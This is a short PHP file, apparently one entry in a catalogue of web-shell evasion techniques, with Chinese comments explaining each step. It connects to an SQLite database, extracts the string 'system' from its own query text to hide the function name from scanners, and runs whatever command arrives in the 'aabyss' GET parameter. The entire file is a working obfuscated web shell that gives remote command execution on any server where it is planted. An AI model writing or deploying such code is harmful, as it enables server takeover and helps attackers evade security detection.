<?php
// 6.1 Sqlite数据库：先写入本地Sqlite文件然后读取敏感内容
// 配合 file_put_contents() 写入数据库：
// $datatest = "[文件的base64编码]";
// file_put_contents('./AabyssZG.db', base64_decode($datatest));
$path = "AabyssZG.db";
$db = new PDO("sqlite:" . $path);
//连接数据库后查询敏感关键词
$sql_stmt = $db->prepare('select * from test where name="system"');
$sql_stmt->execute();
//提取敏感关键词并进行拼接
$f = substr($sql_stmt->queryString, -7, 6);
$f($_GET['aabyss']);       //system($_GET['aabyss']);

?>
